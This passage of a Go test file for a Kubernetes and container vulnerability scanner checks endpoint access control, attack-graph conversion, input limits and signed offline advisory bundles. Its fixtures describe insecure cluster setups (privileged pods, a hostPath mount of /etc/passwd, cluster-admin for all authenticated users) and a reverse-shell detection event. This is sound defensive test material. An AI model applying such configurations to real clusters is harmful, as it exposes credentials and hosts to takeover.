package api

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"reflect"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/analyzer"
	"github.com/lilfrogdev/vulnfrog/internal/auth"
	"github.com/lilfrogdev/vulnfrog/internal/ebpf"
	"github.com/lilfrogdev/vulnfrog/internal/k8s"
	"github.com/lilfrogdev/vulnfrog/internal/logstore"
	"github.com/lilfrogdev/vulnfrog/internal/models"
	"github.com/lilfrogdev/vulnfrog/internal/oci"
	"github.com/lilfrogdev/vulnfrog/internal/store"
)

type k8sOCIMockOSV struct {
	mu    sync.Mutex
	calls int
	resp  map[string][]analyzer.Vulnerability
	err   error
}

func (m *k8sOCIMockOSV) QueryBatch(ctx context.Context, pkgs []models.PackageInfo) (map[string][]analyzer.Vulnerability, error) {
	m.mu.Lock()
	m.calls++
	m.mu.Unlock()
	if m.err != nil {
		return nil, m.err
	}
	if m.resp != nil {
		return m.resp, nil
	}
	return map[string][]analyzer.Vulnerability{}, nil
}

func (m *k8sOCIMockOSV) callCount() int {
	m.mu.Lock()
	defer m.mu.Unlock()
	return m.calls
}

func offlineTriage() *analyzer.TriageEngine {
	return analyzer.NewTriageEngine(analyzer.TriageOptions{OfflineOnly: true})
}

func k8sOCIViewerPrincipal() *auth.Principal {
	p := &auth.Principal{
		Kind:        auth.PrincipalAPIKey,
		ID:          "key_viewer",
		WorkspaceID: models.DefaultWorkspaceID,
		Permissions: []string{models.PermComplianceRead},
	}
	p.IndexPermissions()
	return p
}

func k8sOCIAdminPrincipal() *auth.Principal {
	p := &auth.Principal{
		Kind:        auth.PrincipalAPIKey,
		ID:          "key_admin",
		WorkspaceID: models.DefaultWorkspaceID,
		Permissions: []string{models.PermScansEvaluate, models.PermComplianceRead},
	}
	p.IndexPermissions()
	return p
}

func postK8sEvaluate(t *testing.T, s *Server, p *auth.Principal, body []byte) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(http.MethodPost, "/api/v1/k8s/evaluate", bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	rr := httptest.NewRecorder()
	s.handleK8sEvaluate(rr, req, p)
	return rr
}

func postOCIScan(t *testing.T, s *Server, p *auth.Principal, body []byte) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(http.MethodPost, "/api/v1/oci/scan", bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	rr := httptest.NewRecorder()
	s.handleOCIScan(rr, req, p)
	return rr
}

func postRoute(t *testing.T, s *Server, target, token string, body []byte) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(http.MethodPost, target, bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	rr := httptest.NewRecorder()
	s.Handler().ServeHTTP(rr, req)
	return rr
}

func TestK8sOCIRoutesRBAC(t *testing.T) {
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:            analyzer.New(nil),
		Triage:              offlineTriage(),
		OCIOnlineOSVQuerier: &k8sOCIMockOSV{},
	})
	ctx := context.Background()
	_, viewerKey, err := s.auth.CreateAPIKey(ctx, models.DefaultWorkspaceID, "viewer", []string{models.PermComplianceRead}, nil)
	if err != nil {
		t.Fatalf("create viewer key: %v", err)
	}
	_, adminKey, err := s.auth.CreateAPIKey(ctx, models.DefaultWorkspaceID, "admin", []string{models.PermScansEvaluate, models.PermComplianceRead}, nil)
	if err != nil {
		t.Fatalf("create admin key: %v", err)
	}
	k8sBody := []byte(`{"cluster":{"cluster_name":"c1","pods":[]}}`)
	ociBody, err := json.Marshal(OCIScanRequest{Packages: []oci.ImagePackage{{
		Name: "openssl", Version: "1.0.0", Ecosystem: "npm", Manager: "npm",
	}}})
	if err != nil {
		t.Fatalf("marshal oci request: %v", err)
	}

	cases := []struct {
		name   string
		target string
		token  string
		body   []byte
		want   int
	}{
		{name: "k8s unauthenticated", target: "/api/v1/k8s/evaluate", body: k8sBody, want: http.StatusUnauthorized},
		{name: "oci unauthenticated", target: "/api/v1/oci/scan", body: ociBody, want: http.StatusUnauthorized},
		{name: "viewer oci forbidden", target: "/api/v1/oci/scan", token: viewerKey, body: ociBody, want: http.StatusForbidden},
		{name: "viewer k8s allowed", target: "/api/v1/k8s/evaluate", token: viewerKey, body: k8sBody, want: http.StatusOK},
		{name: "admin k8s allowed", target: "/api/v1/k8s/evaluate", token: adminKey, body: k8sBody, want: http.StatusOK},
		{name: "admin oci allowed", target: "/api/v1/oci/scan", token: adminKey, body: ociBody, want: http.StatusOK},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			rr := postRoute(t, s, tc.target, tc.token, tc.body)
			if rr.Code != tc.want {
				t.Fatalf("status = %d, want %d: %s", rr.Code, tc.want, rr.Body.String())
			}
		})
	}
}

func TestK8sSnapshotToGraphInputSemantics(t *testing.T) {
	falseVal := false
	trueVal := true
	snap := k8s.ClusterSnapshot{
		ClusterName:   "prod-cluster",
		CloudProvider: "eks",
		ServiceAccounts: []k8s.ServiceAccount{
			{Name: "locked", Namespace: "prod", AutomountServiceAccountToken: &falseVal},
			{Name: "open", Namespace: "prod", AutomountServiceAccountToken: &trueVal},
		},
		Services: []k8s.Service{
			{Name: "web-lb", Namespace: "prod", Type: "LoadBalancer", Selector: map[string]string{"app": "web"}},
			{Name: "empty-selector", Namespace: "prod", Type: "LoadBalancer", Selector: map[string]string{}},
			{Name: "missing-key", Namespace: "prod", Type: "NodePort", Selector: map[string]string{"missing": ""}},
			{Name: "empty-value", Namespace: "prod", Type: "NodePort", Selector: map[string]string{"empty": ""}},
		},
		Pods: []k8s.Pod{
			{
				Name:               "web",
				Namespace:          "prod",
				ServiceAccountName: "locked",
				Labels:             map[string]string{"app": "web"},
				Containers: []k8s.Container{
					{Name: "app", Image: "ghcr.io/acme/web:1.0", ImageDigest: "sha256:aaa", HostPorts: []int{8080}, SecurityContext: &k8s.ContainerSecurityContext{Privileged: &trueVal}},
				},
				InitContainers:      []k8s.Container{{Name: "init", Image: "busybox:1.36"}},
				EphemeralContainers: []k8s.Container{{Name: "debug", Image: "curlimages/curl:8.0"}},
				Volumes: []k8s.Volume{
					{Name: "etc", HostPath: "/etc/passwd"},
					{Name: "opt", HostPath: "/opt/data"},
				},
			},
			{
				Name:                         "no-selector-match",
				Namespace:                    "prod",
				ServiceAccountName:           "open",
				AutomountServiceAccountToken: &falseVal,
				Labels:                       map[string]string{},
			},
			{
				Name:      "empty-value-pod",
				Namespace: "prod",
				Labels:    map[string]string{"empty": ""},
			},
		},
		ClusterRoles: []k8s.RBACRole{
			{Name: "secret-reader", Rules: []k8s.PolicyRule{{APIGroups: []string{""}, Resources: []string{"secrets"}, Verbs: []string{"get", "list"}}}},
			{Name: "cluster-admin", Rules: []k8s.PolicyRule{{APIGroups: []string{"*"}, Resources: []string{"*"}, Verbs: []string{"*"}}}},
		},
		RoleBindings: []k8s.RBACBinding{
			{Name: "prod-bind", Namespace: "prod", RoleKind: "ClusterRole", RoleName: "secret-reader", Subjects: []k8s.RBACSubject{{Kind: "ServiceAccount", Name: "locked"}}},
		},
		ClusterRoleBindings: []k8s.RBACBinding{
			{Name: "admin-bind", RoleKind: "ClusterRole", RoleName: "cluster-admin", Subjects: []k8s.RBACSubject{{Kind: "Group", Name: "system:authenticated"}}},
		},
	}
	input := K8sSnapshotToGraphInput(snap)
	if input.ClusterName != "prod-cluster" || input.CloudProvider != "eks" {
		t.Fatalf("cluster metadata = %+v", input)
	}
	if len(input.Pods) != 3 {
		t.Fatalf("pods = %d, want 3", len(input.Pods))
	}
	web := input.Pods[0]
	if web.AutomountToken {
		t.Fatal("pod locked service account should disable automount")
	}
	if !web.Privileged || !web.Exposed || !strings.Contains(web.ExposureKind, "LoadBalancer") || !strings.Contains(web.ExposureKind, "hostPort") {
		t.Fatalf("web exposure/privileged = %+v", web)
	}
	if len(web.Containers) != 3 || web.Containers[1].Kind != "init" || web.Containers[2].Kind != "ephemeral" {
		t.Fatalf("containers = %+v", web.Containers)
	}
	if len(web.HostPaths) != 1 || web.HostPaths[0] != "/etc/passwd" {
		t.Fatalf("sensitive host paths = %v", web.HostPaths)
	}
	if input.Pods[1].AutomountToken {
		t.Fatal("pod automount override should disable automount")
	}
	if !input.Pods[2].AutomountToken {
		t.Fatal("default automount should be true")
	}
	if input.Pods[1].Exposed {
		t.Fatalf("empty-selector service incorrectly matched pod: %+v", input.Pods[1])
	}
	if !input.Pods[2].Exposed || !strings.Contains(input.Pods[2].ExposureKind, "NodePort") {
		t.Fatalf("empty-string selector value should match existing pod label key: %+v", input.Pods[2])
	}
	if len(input.RBACGrants) != 2 {
		t.Fatalf("rbac grants = %+v", input.RBACGrants)
	}
	roleGrant := input.RBACGrants[0]
	if roleGrant.Scope != "namespace:prod" || roleGrant.SubjectNS != "prod" || !roleGrant.SecretRead || roleGrant.RoleKind != "ClusterRole" {
		t.Fatalf("role binding grant = %+v", roleGrant)
	}
	clusterGrant := input.RBACGrants[1]
	if clusterGrant.Scope != "cluster" || !clusterGrant.ClusterAdmin || !clusterGrant.Wildcard || clusterGrant.RoleKind != "ClusterRole" {
		t.Fatalf("cluster role binding grant = %+v", clusterGrant)
	}
}

func TestK8sEvaluateEndToEnd(t *testing.T) {
	mock := &k8sOCIMockOSV{}
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:            analyzer.New(nil),
		Triage:              offlineTriage(),
		OCIOnlineOSVQuerier: mock,
	})
	digest := "sha256:" + strings.Repeat("a", 64)
	now := time.Now().UTC()
	reqBody := K8sEvaluateRequest{
		Cluster: &k8s.ClusterSnapshot{
			ClusterName:   "prod-cluster",
			CloudProvider: "eks",
			Pods: []k8s.Pod{{
				Name:               "web",
				Namespace:          "prod",
				ServiceAccountName: "web-sa",
				Labels:             map[string]string{"app": "web"},
				HostPID:            true,
				Containers: []k8s.Container{{
					Name:        "app",
					Image:       "ghcr.io/acme/web:1.0",
					ImageDigest: digest,
					SecurityContext: &k8s.ContainerSecurityContext{
						Privileged: boolPointer(true),
					},
				}},
				Volumes: []k8s.Volume{{Name: "host", HostPath: "/etc"}},
			}},
			Services: []k8s.Service{{
				Name: "web-lb", Namespace: "prod", Type: "LoadBalancer", Selector: map[string]string{"app": "web"},
			}},
			ClusterRoles: []k8s.RBACRole{{
				Name: "risky",
				Rules: []k8s.PolicyRule{{
					APIGroups: []string{""},
					Resources: []string{"secrets", "pods/exec"},
					Verbs:     []string{"get", "list", "create"},
				}},
			}},
			ClusterRoleBindings: []k8s.RBACBinding{{
				Name: "bind-risky", RoleKind: "ClusterRole", RoleName: "risky",
				Subjects: []k8s.RBACSubject{{Kind: "ServiceAccount", Name: "web-sa", Namespace: "prod"}},
			}},
		},
		AuditLog: `{"auditID":"audit-1","stage":"ResponseComplete","verb":"create","requestURI":"/api/v1/namespaces/prod/pods/web/exec","user":{"username":"alice"},"objectRef":{"resource":"pods","subresource":"exec","namespace":"prod","name":"web"},"responseStatus":{"code":101},"requestReceivedTimestamp":"2026-01-01T00:00:00Z"}` + "\n",
		Images: []oci.ScanReport{{
			Image:    oci.ImageMetadata{Reference: "ghcr.io/acme/web:1.0", Digest: digest},
			Complete: true,
			Packages: []oci.ImagePackage{{Name: "openssl", Version: "3.0.0", Ecosystem: "Ubuntu:24.04", Manager: "dpkg"}},
			Vulnerabilities: []oci.ImageVulnerability{{
				VulnID: "CVE-2025-9001", CVEIDs: []string{"CVE-2025-9001"}, Severity: models.SeverityCritical,
				Package: "openssl", Version: "3.0.0", Ecosystem: "Ubuntu:24.04", Manager: "dpkg",
			}},
		}},
		RuntimeEvents: []models.RuntimeEvent{{
			ID: "evt-1", Timestamp: now, Kind: models.RuntimeKindExec, Severity: models.SeverityCritical,
			RuleID: ebpf.RuleReverseShell, RuleTitle: "Reverse shell", Comm: "bash",
			PodName: "web", PodNamespace: "prod", ImageDigest: digest,
		}},
	}
	raw, err := json.Marshal(reqBody)
	if err != nil {
		t.Fatalf("marshal request: %v", err)
	}
	rr := postK8sEvaluate(t, s, k8sOCIViewerPrincipal(), raw)
	if rr.Code != http.StatusOK {
		t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
	}
	var resp K8sEvaluateResponse
	if err := json.Unmarshal(rr.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode response: %v", err)
	}
	if resp.ClusterName != "prod-cluster" || resp.CloudProvider != "eks" || !resp.Complete {
		t.Fatalf("response metadata = %+v", resp)
	}
	if resp.Posture == nil || len(resp.Posture.Findings) == 0 {
		t.Fatalf("expected posture findings, got %+v", resp.Posture)
	}
	postureRules := map[string]bool{}
	for _, f := range resp.Posture.Findings {
		postureRules[f.RuleID] = true
	}
	for _, rule := range []string{"K8S-001", "K8S-002", "K8S-003", "K8S-005", "K8S-008", "K8S-009"} {
		if !postureRules[rule] {
			t.Fatalf("missing posture rule %s in %v", rule, postureRules)
		}
	}
	if resp.Audit == nil || len(resp.Audit.Findings) == 0 {
		t.Fatalf("expected audit findings, got %+v", resp.Audit)
	}
	foundAuditRule := false
	for _, f := range resp.Audit.Findings {
		if f.RuleID == "K8S-AUDIT-001" {
			foundAuditRule = true
		}
	}
	if !foundAuditRule {
		t.Fatalf("missing K8S-AUDIT-001 in %+v", resp.Audit.Findings)
	}
	pathTypes := map[string]bool{}
	for _, path := range resp.AttackPaths {
		pathTypes[path.Kind] = true
	}
	for _, typ := range []string{models.AttackPathK8sRBACEscalation, models.AttackPathK8sExposedImage, models.AttackPathK8sRuntimePod} {
		if !pathTypes[typ] {
			t.Fatalf("missing attack path %s in %v", typ, pathTypes)
		}
	}
	if mock.callCount() != 0 {
		t.Fatalf("k8s evaluate made %d OCI OSV calls, want 0", mock.callCount())
	}
}

func boolPointer(v bool) *bool { return &v }

func TestK8sEvaluateJSONBoundsAndAggregateLimits(t *testing.T) {
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer: analyzer.New(nil),
		Triage:   offlineTriage(),
	})
	p := k8sOCIViewerPrincipal()

	nulls := `{"cluster":{"cluster_name":"c"},"runtime_events":[` + strings.Repeat("null,", 100000) + `null]}`
	cases := []struct {
		name string
		body []byte
	}{
		{name: "over 100k array elements", body: []byte(nulls)},
		{name: "unknown field", body: []byte(`{"cluster":{"cluster_name":"c"},"bogus":true}`)},
		{name: "empty request", body: []byte(`{}`)},
	}
	containers := make([]map[string]string, 6001)
	for i := range containers {
		containers[i] = map[string]string{"name": "c", "image": "i"}
	}
	tooManyContainers, err := json.Marshal(map[string]any{
		"cluster": map[string]any{
			"cluster_name": "c",
			"pods":         []map[string]any{{"name": "p", "namespace": "ns", "containers": containers}},
		},
	})
	if err != nil {
		t.Fatalf("marshal containers body: %v", err)
	}
	cases = append(cases, struct {
		name string
		body []byte
	}{name: "too many containers", body: tooManyContainers})

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			rr := postK8sEvaluate(t, s, p, tc.body)
			if rr.Code != http.StatusBadRequest {
				t.Fatalf("status = %d, want 400: %s", rr.Code, rr.Body.String())
			}
		})
	}
}

func TestK8sEvaluateRejectsOversizedIdentifiersAndAllowsLargeAuditLog(t *testing.T) {
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer: analyzer.New(nil),
		Triage:   offlineTriage(),
	})
	p := k8sOCIViewerPrincipal()
	big := strings.Repeat("x", 100<<10)
	oversized := []struct {
		name string
		req  K8sEvaluateRequest
	}{
		{
			name: "oversized pod name",
			req: K8sEvaluateRequest{Cluster: &k8s.ClusterSnapshot{
				ClusterName: "c",
				Pods:        []k8s.Pod{{Name: big, Namespace: "ns"}},
			}},
		},
		{
			name: "oversized cluster name",
			req:  K8sEvaluateRequest{Cluster: &k8s.ClusterSnapshot{ClusterName: big}},
		},
		{
			name: "oversized runtime event field",
			req:  K8sEvaluateRequest{RuntimeEvents: []models.RuntimeEvent{{Kind: models.RuntimeKindExec, PodName: big}}},
		},
	}
	for _, tc := range oversized {
		t.Run(tc.name, func(t *testing.T) {
			body, err := json.Marshal(tc.req)
			if err != nil {
				t.Fatalf("marshal request: %v", err)
			}
			rr := postK8sEvaluate(t, s, p, body)
			if rr.Code != http.StatusBadRequest {
				t.Fatalf("status = %d, want 400: %s", rr.Code, rr.Body.String())
			}
		})
	}

	t.Run("aggregate identifier bytes", func(t *testing.T) {
		pods := make([]k8s.Pod, 700)
		value := strings.Repeat("n", maxK8sJSONIdentifierBytes)
		for i := range pods {
			pods[i] = k8s.Pod{Name: fmt.Sprintf("pod-%d", i), Namespace: "ns", Labels: map[string]string{"k": value}}
		}
		body, err := json.Marshal(K8sEvaluateRequest{Cluster: &k8s.ClusterSnapshot{ClusterName: "c", Pods: pods}})
		if err != nil {
			t.Fatalf("marshal request: %v", err)
		}
		rr := postK8sEvaluate(t, s, p, body)
		if rr.Code != http.StatusBadRequest {
			t.Fatalf("status = %d, want 400: %s", rr.Code, rr.Body.String())
		}
	})

	bigAudit := `{"auditID":"a1","stage":"ResponseComplete","verb":"get","requestURI":"/healthz","user":{"username":"system:anonymous"},"responseStatus":{"code":200},"stageTimestamp":"2026-01-01T00:00:00Z","detail":"` + strings.Repeat("d", 150<<10) + "\"}\n"
	body, err := json.Marshal(K8sEvaluateRequest{AuditLog: bigAudit})
	if err != nil {
		t.Fatalf("marshal audit request: %v", err)
	}
	rr := postK8sEvaluate(t, s, p, body)
	if rr.Code != http.StatusOK {
		t.Fatalf("large audit_log status = %d, want 200: %s", rr.Code, rr.Body.String())
	}
	var resp K8sEvaluateResponse
	if err := json.Unmarshal(rr.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode response: %v", err)
	}
	if !resp.Complete || resp.Audit == nil || resp.Audit.LinesScanned != 1 {
		t.Fatalf("large audit_log response = %+v", resp)
	}
}

func TestK8sEvaluateGraphTruncationMarksIncomplete(t *testing.T) {
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer: analyzer.New(nil),
		Triage:   offlineTriage(),
	})
	const podCount = 501
	pods := make([]k8s.Pod, 0, podCount)
	for i := 0; i < podCount; i++ {
		pods = append(pods, k8s.Pod{
			Name:               fmt.Sprintf("pod-%03d", i),
			Namespace:          "prod",
			ServiceAccountName: "shared-sa",
			Labels:             map[string]string{"app": "web"},
		})
	}
	snap := &k8s.ClusterSnapshot{
		ClusterName: "prod",
		Pods:        pods,
		Services: []k8s.Service{{
			Name: "web-lb", Namespace: "prod", Type: "LoadBalancer", Selector: map[string]string{"app": "web"},
		}},
		ClusterRoleBindings: []k8s.RBACBinding{{
			Name: "shared-admin", RoleKind: "ClusterRole", RoleName: "cluster-admin",
			Subjects: []k8s.RBACSubject{{Kind: "ServiceAccount", Name: "shared-sa", Namespace: "prod"}},
		}},
	}
	body, err := json.Marshal(K8sEvaluateRequest{Cluster: snap})
	if err != nil {
		t.Fatalf("marshal truncation request: %v", err)
	}
	rr := postK8sEvaluate(t, s, k8sOCIViewerPrincipal(), body)
	if rr.Code != http.StatusOK {
		t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
	}
	var resp K8sEvaluateResponse
	if err := json.Unmarshal(rr.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode response: %v", err)
	}
	if resp.Complete {
		t.Fatalf("expected incomplete response on graph truncation: %+v", resp)
	}
	if !hasWarningContaining(resp.Warnings, "attack graph correlation reached safety bounds") {
		t.Fatalf("missing graph truncation warning: %v", resp.Warnings)
	}
}

func TestK8sSnapshotToGraphInputClampsIdentifiersAndCancels(t *testing.T) {
	huge := strings.Repeat("x", maxK8sGraphIdentifierBytes*4)
	snap := k8s.ClusterSnapshot{
		ClusterName:   huge,
		CloudProvider: huge,
		Pods: []k8s.Pod{{
			Name:               huge,
			Namespace:          huge,
			ServiceAccountName: huge,
			Volumes:            []k8s.Volume{{Name: "host", HostPath: "/etc/" + huge}},
			Containers:         []k8s.Container{{Name: huge, Image: huge, ImageDigest: huge}},
		}},
		ClusterRoles: []k8s.RBACRole{{
			Name: huge,
			Rules: []k8s.PolicyRule{{
				APIGroups: []string{"*"},
				Resources: []string{"*"},
				Verbs:     []string{"*", "escalate"},
			}},
		}},
		ClusterRoleBindings: []k8s.RBACBinding{{
			Name: huge, RoleKind: "ClusterRole", RoleName: huge,
			Subjects: []k8s.RBACSubject{{Kind: "ServiceAccount", Name: huge, Namespace: huge}},
		}},
	}
	input, err := k8sSnapshotToGraphInputContext(context.Background(), snap)
	if err != nil {
		t.Fatalf("convert snapshot: %v", err)
	}
	check := func(where, value string) {
		if len(value) > maxK8sGraphIdentifierBytes {
			t.Fatalf("%s len = %d, want <= %d", where, len(value), maxK8sGraphIdentifierBytes)
		}
	}
	check("cluster_name", input.ClusterName)
	check("cloud_provider", input.CloudProvider)
	pod := input.Pods[0]
	check("pod.name", pod.Name)
	check("pod.namespace", pod.Namespace)
	check("pod.service_account", pod.ServiceAccount)
	check("pod.exposure_kind", pod.ExposureKind)
	check("pod.host_path", pod.HostPaths[0])
	container := pod.Containers[0]
	check("container.name", container.Name)
	check("container.kind", container.Kind)
	check("container.image", container.Image)
	check("container.image_digest", container.ImageDigest)
	grant := input.RBACGrants[0]
	check("grant.binding_name", grant.BindingName)
	check("grant.scope", grant.Scope)
	check("grant.role_kind", grant.RoleKind)
	check("grant.role_name", grant.RoleName)
	check("grant.subject_kind", grant.SubjectKind)
	check("grant.subject_name", grant.SubjectName)
	check("grant.subject_namespace", grant.SubjectNS)
	if !grant.Wildcard || len(grant.EscalateVerbs) != 1 {
		t.Fatalf("grant risk summary = %+v", grant)
	}
	check("grant.escalate_verb", grant.EscalateVerbs[0])

	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if _, err := k8sSnapshotToGraphInputContext(ctx, snap); !errors.Is(err, context.Canceled) {
		t.Fatalf("canceled context error = %v, want context.Canceled", err)
	}
}

func TestOCIScanReportToGraphInputClampsIdentifiers(t *testing.T) {
	huge := strings.Repeat("y", maxK8sGraphIdentifierBytes*4)
	rep := oci.ScanReport{
		Image: oci.ImageMetadata{Reference: huge, Digest: huge},
		Vulnerabilities: []oci.ImageVulnerability{{
			VulnID: huge, CVEIDs: []string{huge}, Severity: models.SeverityHigh,
			Package: huge, Version: huge, Ecosystem: huge, FixedVersion: huge, LayerDigest: huge,
		}},
	}
	got := OCIScanReportToGraphInput(rep)
	check := func(where, value string) {
		if len(value) > maxK8sGraphIdentifierBytes {
			t.Fatalf("%s len = %d, want <= %d", where, len(value), maxK8sGraphIdentifierBytes)
		}
	}
	check("reference", got.Reference)
	check("digest", got.Digest)
	vuln := got.Vulnerabilities[0]
	check("vuln_id", vuln.VulnID)
	check("cve_id", vuln.CVEIDs[0])
	check("package", vuln.Package)
	check("version", vuln.Version)
	check("ecosystem", vuln.Ecosystem)
	check("fixed", vuln.Fixed)
	check("layer_digest", vuln.LayerDigest)
}

func TestOCIScanReportToGraphInput(t *testing.T) {
	rep := oci.ScanReport{
		Image: oci.ImageMetadata{Reference: "ghcr.io/acme/web:1.0", Digest: "sha256:abc"},
		Vulnerabilities: []oci.ImageVulnerability{{
			VulnID: "CVE-2025-1", CVEIDs: []string{"CVE-2025-1"}, Severity: models.SeverityHigh,
			Package: "openssl", Version: "1.0", Ecosystem: "Ubuntu:24.04", FixedVersion: "1.1",
			KEV: true, EPSSScore: 0.9, LayerIndex: 2, LayerDigest: "sha256:layer",
		}},
	}
	got := OCIScanReportToGraphInput(rep)
	if got.Reference != rep.Image.Reference || got.Digest != rep.Image.Digest || len(got.Vulnerabilities) != 1 {
		t.Fatalf("graph input = %+v", got)
	}
	v := got.Vulnerabilities[0]
	if v.VulnID != "CVE-2025-1" || v.Fixed != "1.1" || !v.KEV || v.EPSSScore != 0.9 || v.LayerIndex != 2 || v.LayerDigest != "sha256:layer" {
		t.Fatalf("vuln mapping = %+v", v)
	}
}

func testOCIBundleBytes(t *testing.T) []byte {
	t.Helper()
	raw, err := json.Marshal(map[string]any{
		"advisories": []map[string]any{{
			"id":       "CVE-2025-1111",
			"summary":  "offline openssl issue",
			"severity": "critical",
			"affected_packages": []map[string]any{{
				"name":      "openssl",
				"ecosystem": "Ubuntu:24.04",
				"versions":  []string{"3.0.0-1"},
				"fixed":     "3.0.0-2",
			}},
		}},
		"kev_cves": map[string]string{"CVE-2025-1111": "2025-01-01"},
	})
	if err != nil {
		t.Fatalf("marshal bundle: %v", err)
	}
	return raw
}

func TestOCIScanOfflinePackagesWithVerifiedBundleAndVEX(t *testing.T) {
	priv := newScanSigningKey(t)
	bundleData := testOCIBundleBytes(t)
	bundlePath := filepath.Join(t.TempDir(), "bundle.json")
	signedAt := time.Date(2026, 11, 1, 12, 0, 0, 0, time.UTC)
	writeScanSignedBundle(t, priv, bundlePath, bundleData, signedAt)
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:               analyzer.New(nil),
		Triage:                 offlineTriage(),
		AirgapMode:             true,
		OfflineBundlePath:      bundlePath,
		OfflineBundlePubKey:    &priv.PublicKey,
		OfflineBundleMaxAge:    time.Hour,
		Now:                    func() time.Time { return signedAt.Add(10 * time.Minute) },
		DisableOutboxWorkers:   true,
		DisableAnalysisWorkers: true,
	})
	if _, err := s.reloadOfflineBundleIfChanged(); err != nil {
		t.Fatalf("load signed bundle: %v", err)
	}
	digest := "sha256:" + strings.Repeat("b", 64)
	p := k8sOCIAdminPrincipal()
	baseReq := OCIScanRequest{
		ImageDigest: digest,
		Packages: []oci.ImagePackage{{
			Name: "openssl", Version: "3.0.0-1", Ecosystem: "Ubuntu:24.04", Manager: "dpkg",
		}},
	}
	body, err := json.Marshal(baseReq)
	if err != nil {
		t.Fatalf("marshal request: %v", err)
	}
	rr := postOCIScan(t, s, p, body)
	if rr.Code != http.StatusOK {
		t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
	}
	var report oci.ScanReport
	if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
		t.Fatalf("decode report: %v", err)
	}
	if !report.Complete || report.Partial {
		t.Fatalf("verified offline bundle report incomplete: %+v", report)
	}
	if len(report.Vulnerabilities) != 1 || report.Vulnerabilities[0].VulnID != "CVE-2025-1111" || !report.Vulnerabilities[0].KEV {
		t.Fatalf("vulnerabilities = %+v", report.Vulnerabilities)
	}

	vex := json.RawMessage(`{"statements":[{"vulnerability":{"name":"CVE-2025-1111"},"products":["@` + digest + `"],"status":"not_affected","justification":"component_not_present"}]}`)
	vexReq := baseReq
	vexReq.VEX = vex
	body, err = json.Marshal(vexReq)
	if err != nil {
		t.Fatalf("marshal vex request: %v", err)
	}
	rr = postOCIScan(t, s, p, body)
	if rr.Code != http.StatusOK {
		t.Fatalf("vex status = %d: %s", rr.Code, rr.Body.String())
	}
	report = oci.ScanReport{}
	if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
		t.Fatalf("decode vex report: %v", err)
	}
	if !report.Complete || len(report.Vulnerabilities) != 0 || len(report.VEXSuppressed) != 1 || report.VEXSuppressed[0].VulnID != "CVE-2025-1111" {
		t.Fatalf("vex report = %+v", report)
	}
}

func TestOCIScanBundleExpiryAndUnverifiedIncomplete(t *testing.T) {
	bundle, err := analyzer.ParseOfflineBundle(testOCIBundleBytes(t))
	if err != nil {
		t.Fatalf("parse bundle: %v", err)
	}
	p := k8sOCIAdminPrincipal()
	body, err := json.Marshal(OCIScanRequest{Packages: []oci.ImagePackage{{
		Name: "openssl", Version: "3.0.0-1", Ecosystem: "Ubuntu:24.04", Manager: "dpkg",
	}}})
	if err != nil {
		t.Fatalf("marshal request: %v", err)
	}

	t.Run("expired bundle", func(t *testing.T) {
		s, _ := newScanHandlerServerWithOptions(t, Options{
			Analyzer:             analyzer.New(nil),
			Triage:               offlineTriage(),
			AirgapMode:           true,
			DisableOutboxWorkers: true,
		})
		now := time.Date(2026, 12, 1, 12, 0, 0, 0, time.UTC)
		s.now = func() time.Time { return now }
		s.bundleLoaded = true
		s.bundleVerified = true
		s.bundleSHA256 = "sha256:bundle"
		s.offlineBundleMaxAge = time.Hour
		s.bundleSignedAt = now.Add(-2 * time.Hour)
		rr := postOCIScan(t, s, p, body)
		if rr.Code != http.StatusOK {
			t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
		}
		var report oci.ScanReport
		if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
			t.Fatalf("decode report: %v", err)
		}
		if report.Complete || !report.Partial || len(report.Vulnerabilities) != 0 {
			t.Fatalf("expired report = %+v", report)
		}
		if !hasWarningContaining(report.Warnings, "expired") {
			t.Fatalf("expired warnings = %v", report.Warnings)
		}
	})

	t.Run("unverified bundle", func(t *testing.T) {
		s, _ := newScanHandlerServerWithOptions(t, Options{
			Analyzer:             analyzer.New(nil),
			Triage:               offlineTriage(),
			AirgapMode:           true,
			DisableOutboxWorkers: true,
		})
		s.triage.SetOfflineBundle(bundle)
		s.bundleLoaded = true
		s.bundleVerified = false
		s.bundleSHA256 = "sha256:bundle"
		rr := postOCIScan(t, s, p, body)
		if rr.Code != http.StatusOK {
			t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
		}
		var report oci.ScanReport
		if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
			t.Fatalf("decode report: %v", err)
		}
		if report.Complete || !report.Partial || len(report.Vulnerabilities) != 0 {
			t.Fatalf("unverified report = %+v", report)
		}
		if !hasWarningContaining(report.Warnings, "not signature-verified") {
			t.Fatalf("unverified warnings = %v", report.Warnings)
		}
	})

	t.Run("offline without bundle", func(t *testing.T) {
		s, _ := newScanHandlerServerWithOptions(t, Options{
			Analyzer:             analyzer.New(nil),
			Triage:               offlineTriage(),
